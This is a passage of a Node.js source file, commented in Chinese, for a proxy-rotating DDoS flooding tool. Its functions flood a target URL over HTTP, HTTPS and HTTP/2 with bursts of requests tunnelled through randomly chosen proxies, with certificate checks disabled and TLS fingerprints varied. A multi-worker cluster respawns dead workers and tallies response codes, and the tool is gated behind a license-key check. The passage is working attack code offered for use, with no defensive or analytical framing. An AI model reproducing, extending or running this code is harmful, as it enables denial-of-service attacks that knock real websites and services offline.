        (url.protocol === 'http:' ? ':80' : ':443') : 
        `:${url.port}`),
      headers: connectHeaders
    };
    
    // 创建到代理的连接
    const req = http.request(options);
    req.on('error', () => req.destroy());
    req.setTimeout(15000, () => req.destroy());
    
    req.on('connect', (_, socket, head) => {
      // 直接发送HTTP请求
      for (let i = 0; i < rate; i++) {
        const payload = getPayload();
        socket.write(payload);
        
        // 调试输出请求信息
        if (debugMode) {
          const debugId = createDebugPair();
          if (debugId) {
            // 显示实际发送的完整HTTP请求
            console.log(`\n🔍 [HTTP DEBUG ${debugId}] 发送请求:`);
            console.log('━'.repeat(60));
            console.log('📤 完整HTTP请求:');
            const payloadLines = payload.split('\r\n');
            payloadLines.forEach(line => {
              if (line) console.log(`  ${line}`);
            });
            console.log('━'.repeat(60));

            // 保存debugId供响应使用
            socket.debugId = debugId;
            global.debugCurrentUrl = url.href;
          }
        }
      }
      
      socket.setTimeout(15000);
      socket.setEncoding('utf8');
      
      socket.on('data', (data) => {
        // 解析响应并统计
        const status = data.match(/HTTP\/1\.1 (\d+)/);
        if (status) {
          if (!stats[status[1]]) {
            stats[status[1]] = 0;
          }
          stats[status[1]]++;
          
          // 调试输出响应信息
          if (debugMode) {
            debugResponse('http', status[1], data, data, socket.debugId);
          }
        }
      });
      
      socket.on('error', () => socket.destroy());
      socket.on('timeout', () => socket.destroy());
    });
    
    req.end();
  }, rateInterval * 1000);
}

// HTTPS洪水攻击
function httpsFlood() {
  setInterval(() => {
    // 子进程从proxyList获取代理
    if (proxyList.length === 0) return;
    const proxy = proxyList[Math.floor(Math.random() * proxyList.length)];
    if (!proxy) return;
    const proxyParts = proxy.split(':');
    
    // 解析代理认证 (支持 host:port:user:pass 格式)
    const proxyHost = proxyParts[0];
    const proxyPort = proxyParts[1];
    const proxyUser = proxyParts[2] || null;
    const proxyPass = proxyParts[3] || null;
    
    const connectHeaders = {};
    if (proxyUser && proxyPass) {
      const credentials = Buffer.from(`${proxyUser}:${proxyPass}`).toString('base64');
      connectHeaders['Proxy-Authorization'] = `Basic ${credentials}`;
    }
    
    // 设置代理选项
    const options = {
      host: proxyHost,
      port: proxyPort,
      method: 'CONNECT',
      path: url.hostname + (url.port === '' ? 
        (url.protocol === 'http:' ? ':80' : ':443') : 
        `:${url.port}`),
      headers: connectHeaders
    };
    
    // 创建到代理的连接
    const req = http.request(options);
    req.on('error', () => req.destroy());
    req.setTimeout(15000, () => req.destroy());
    
    req.on('connect', (_, socket, head) => {
      // TLS选项
      const tlsOptions = {
        secure: true,
        socket: socket,
        ciphers: cipherList,
        sigalgs: sigalgs,
        ecdhCurve: ecdhCurve,
        ALPNProtocols: ['http/1.1'],
        honorCipherOrder: false,
        rejectUnauthorized: false,
        servername: url.hostname,
        secureProtocol: 'TLS_client_method'
      };
      
      // 创建TLS连接
      const tlsSocket = tls.connect(tlsOptions, () => {
        // 发送多个请求
        for (let i = 0; i < rate; i++) {
          const payload = getPayload();
          tlsSocket.write(payload);
          
          // 调试输出请求信息
          if (debugMode) {
            const debugId = createDebugPair();
            if (debugId) {
              // 显示实际发送的完整HTTPS请求
              console.log(`\n🔍 [HTTPS DEBUG ${debugId}] 发送请求:`);
              console.log('━'.repeat(60));
              console.log('🔒 完整HTTPS请求:');
              const payloadLines = payload.split('\r\n');
              payloadLines.forEach(line => {
                if (line) console.log(`  ${line}`);
              });
              console.log('━'.repeat(60));

              // 保存debugId供响应使用
              tlsSocket.debugId = debugId;
              global.debugCurrentUrl = url.href;
            }
          }
        }
      });
      
      tlsSocket.setTimeout(15000);
      tlsSocket.setEncoding('utf8');
      
      tlsSocket.on('data', (data) => {
        // 解析响应并统计
        const status = data.match(/HTTP\/1\.1 (\d+)/);
        if (status) {
          if (!stats[status[1]]) {
            stats[status[1]] = 0;
          }
          stats[status[1]]++;
          
          // 调试输出响应信息
          if (debugMode) {
            debugResponse('https', status[1], data, data, tlsSocket.debugId);
          }
        }
      });
      
      tlsSocket.on('error', () => tlsSocket.destroy());
      tlsSocket.on('timeout', () => tlsSocket.destroy());
    });
    
    req.end();
  }, rateInterval * 1000);
}

// HTTP2洪水攻击函数续
function http2Flood() {
  setInterval(() => {
    // 子进程从proxyList获取代理
    if (proxyList.length === 0) return;
    const proxy = proxyList[Math.floor(Math.random() * proxyList.length)];
    if (!proxy) return;
    const proxyParts = proxy.split(':');
    
    // 解析代理认证 (支持 host:port:user:pass 格式)
    const proxyHost = proxyParts[0];
    const proxyPort = proxyParts[1];
    const proxyUser = proxyParts[2] || null;
    const proxyPass = proxyParts[3] || null;
    
    const connectHeaders = {};
    if (proxyUser && proxyPass) {
      const credentials = Buffer.from(`${proxyUser}:${proxyPass}`).toString('base64');
      connectHeaders['Proxy-Authorization'] = `Basic ${credentials}`;
    }
    
    // 设置代理选项
    const options = {
      host: proxyHost,
      port: proxyPort,
      method: 'CONNECT',
      path: url.hostname + (url.port === '' ? 
        (url.protocol === 'http:' ? ':80' : ':443') : 
        `:${url.port}`),
      headers: connectHeaders
    };
    
    // 创建到代理的连接
    const req = http.request(options);
    req.on('error', () => req.destroy());
    req.setTimeout(15000, () => req.destroy());
    
    req.on('connect', (_, socket, head) => {
      // TLS选项
      const tlsOptions = {
        secure: true,
        socket: socket,
        ciphers: cipherList,
        sigalgs: sigalgs,
        ecdhCurve: ecdhCurve,
        ALPNProtocols: ['h2'],
        honorCipherOrder: false,
        rejectUnauthorized: false,
        servername: url.hostname,
        secureProtocol: 'TLS_client_method'
      };
      
      // 创建TLS连接
      const tlsSocket = tls.connect(tlsOptions);
      tlsSocket.setTimeout(15000);
      tlsSocket.on('error', () => tlsSocket.destroy());
      tlsSocket.on('timeout', () => tlsSocket.destroy());
      
      // 创建HTTP2客户端
      const http2Client = http2.connect(targetUrl, {
        settings: http2Settings,
        maxSessionMemory: 3333,
        maxDeflateDynamicTableSize: 4294967295,
        createConnection: () => tlsSocket
      });
      
      http2Client.setTimeout(15000);
      
      http2Client.on('connect', () => {
        const headers = getRandomHeader();
        
        // 发送多个请求
        for (let i = 0; i < rate; i++) {
          const request = http2Client.request(headers);
          request.setEncoding('utf8');
          
          // 调试输出请求信息 (HTTP2)
          if (debugMode) {
            const cookieValue = headers.cookie || 'none';
            const additionalInfo = {
              'User-Agent': headers['user-agent'],
              ':authority': headers[':authority'],
              ':method': headers[':method']
            };
            // 设置调试URL供响应解压使用
            global.debugCurrentUrl = url.href;
            const debugId = createDebugPair();
            debugRequest('http2', cookieValue, customHeaders, additionalInfo, debugId);
            // 保存debugId供响应使用
            request.debugId = debugId;
          }
          
          let responseBody = '';
          
          request.on('response', (responseHeaders) => {
            // 统计响应状态
            if (responseHeaders[':status']) {
              if (!stats[responseHeaders[':status']]) {
                stats[responseHeaders[':status']] = 0;
              }
              stats[responseHeaders[':status']]++;
              
              // 调试输出响应信息 (HTTP2) - 直接输出，不等响应体
              if (debugMode) {
                debugResponse('http2', responseHeaders[':status'], responseHeaders, '', request.debugId);
              }
            }
            request.destroy();
          });
          
          // 对于POST请求，发送数据
          if (method === 'POST') {
            const processedPostData = processPostData(postData);
            request.end(processedPostData);
          } else {
            request.end();
          }
          
          request.on('error', () => {});
        }
      });
      
      http2Client.on('error', () => http2Client.destroy());
      http2Client.on('timeout', () => http2Client.destroy());
    });
    
    req.end();
  }, rateInterval * 1000);
}

// 主函数
function main() {
  // 根据请求协议选择攻击方法
  switch (version) {
    case 'http':
      httpFlood();
      break;
    case 'https':
      httpsFlood();
      break;
    case 'http2':
      http2Flood();
      break;
    default:
      http2Flood();
  }
  
  // 子进程在指定时间后退出
  setTimeout(() => {
    process.exit(0);
  }, duration * 1000);
}

// 初始化设置
setupHttp2Settings();

// 主程序入口
if (cluster.isMaster) {
  const workers = {};
  let globalStats = {};
  
  // 先验证密钥
  const auth = new Authenticate();
  auth.verify(parser.args.key)
    .then(async valid => {
      if (!valid) {
        console.log("Invalid keys");
        process.exit(1);
      }
      
      // 密钥验证成功后，才初始化代理管理器
      const rotationMinutes = parseTimeToMinutes(parser.args.minutes);
      
      // 智能API模式识别
      let proxyFile = parser.args.proxy;
      
      // 如果用户指定了轮换间隔和API文件，但没有显式指定代理文件（使用默认值proxy.txt）
      // 则自动切换为纯API模式
      if (rotationMinutes > 0 && parser.args.api && proxyFile === 'proxy.txt') {
        // 检查API文件是否存在
        if (fs.existsSync(parser.args.api)) {
          proxyFile = 'none';
          console.log('[INFO] 🆕 智能API模式：检测到API轮换配置，自动切换为纯API模式');
          console.log('[INFO] 提示：无需指定 -p none，系统已自动识别');
        } else if (!fs.existsSync('proxy.txt')) {
          // 如果代理文件和API文件都不存在，但指定了轮换，也切换为纯API模式
          proxyFile = 'none';
          console.log('[INFO] 🆕 智能API模式：未找到proxy.txt，自动切换为纯API模式');
        }
      }
      
      proxyRotator = new ProxyRotator(
        proxyFile, 
        parser.args.api, 
        rotationMinutes
      );
      
      // 等待初始化完成（特别是从API获取代理）
      if (proxyRotator.startRotation) {
        await proxyRotator.startRotation();
      }
      
      // 修改ProxyRotator的refreshProxies方法，添加广播功能
      const originalRefreshProxies = proxyRotator.refreshProxies.bind(proxyRotator);
      proxyRotator.refreshProxies = async function() {
        await originalRefreshProxies();
        
        // 广播新代理到所有worker
        const updatedProxies = this.currentProxies;
        for (const id in cluster.workers) {
          if (cluster.workers[id] && cluster.workers[id].state === 'online') {
            cluster.workers[id].send({ 
              type: 'updateProxies', 
              proxies: updatedProxies 
            });
          }
        }
      };
      
      // 设置超时，在指定时间后结束
      setTimeout(() => {
        if (proxyRotator) {
          proxyRotator.stop();
        }
        process.exit(0);
      }, duration * 1000);
      
      // 创建子进程
      for (let i = 0; i < thread; i++) {
        const worker = cluster.fork();
        
        // 新worker启动后，立即发送当前代理列表
        worker.on('online', () => {
          worker.send({ 
            type: 'updateProxies', 
            proxies: proxyRotator.currentProxies 
          });
        });
      }
    })
    .catch(() => {
      console.log("Invalid keys");
      process.exit(1);
    });
  
  // 处理worker消息
  cluster.on('message', (worker, message) => {
    // 处理统计消息
    if (!message.type || message.type !== 'updateProxies') {
      workers[worker.id] = [worker, message];
    }
  });
  
  // 处理worker退出
  cluster.on('exit', (worker, code, signal) => {
    console.log(`Worker ${worker.process.pid} died`);
    const newWorker = cluster.fork();
    
    // 新worker启动后，立即发送当前代理列表
    newWorker.on('online', () => {
      newWorker.send({ 
        type: 'updateProxies', 
        proxies: proxyRotator.currentProxies 
      });
    });
  });
  
  // 主进程统一汇总并输出统计
  setInterval(() => {
    let aggregatedStats = {};
    
    // 汇总所有worker的统计数据
    for (let w in workers) {
      if (workers[w] && workers[w][0].state === 'online') {
        const workerStats = workers[w][1];
        if (workerStats) {
          for (let code in workerStats) {
            if (!aggregatedStats[code]) {
              aggregatedStats[code] = 0;
            }
            aggregatedStats[code] += workerStats[code];
          }
        }
      }
    }
    
    // 累加到全局统计
    for (let code in aggregatedStats) {
      if (!globalStats[code]) {
        globalStats[code] = 0;
      }
      globalStats[code] += aggregatedStats[code];
    }
    
    // 输出带颜色的统计
    if (Object.keys(globalStats).length > 0) {
      let coloredOutput = [];
      for (let code in globalStats) {
        let colorCode = '';
        let resetCode = '\x1b[0m';
        
        // 根据状态码设置颜色
        if (code >= 200 && code < 300) {
          colorCode = '\x1b[32m'; // 绿色 - 2xx 成功
        } else if (code >= 300 && code < 400) {
          colorCode = '\x1b[33m'; // 黄色 - 3xx 重定向
        } else if (code >= 400 && code < 500) {
          colorCode = '\x1b[31m'; // 红色 - 4xx 客户端错误
        } else if (code >= 500) {
          colorCode = '\x1b[35m'; // 紫色 - 5xx 服务器错误
        } else {
          colorCode = '\x1b[36m'; // 青色 - 其他
        }
        
        coloredOutput.push(`${colorCode}"${code}": ${globalStats[code]}${resetCode}`);
      }
      
      console.log(`{ ${coloredOutput.join(', ')} }`);
    }
  }, 1000);
  
} else {
  // 子进程接收代理更新
  process.on('message', (msg) => {
    if (msg && msg.type === 'updateProxies') {
      proxyList = msg.proxies || [];
    }
  });
  
  // 子进程执行攻击
  main();
  
  // 子进程定期发送统计数据到主进程
  setInterval(() => {
    if (Object.keys(stats).length > 0) {
      process.send(stats);
      stats = {};
    }
  }, 950);
}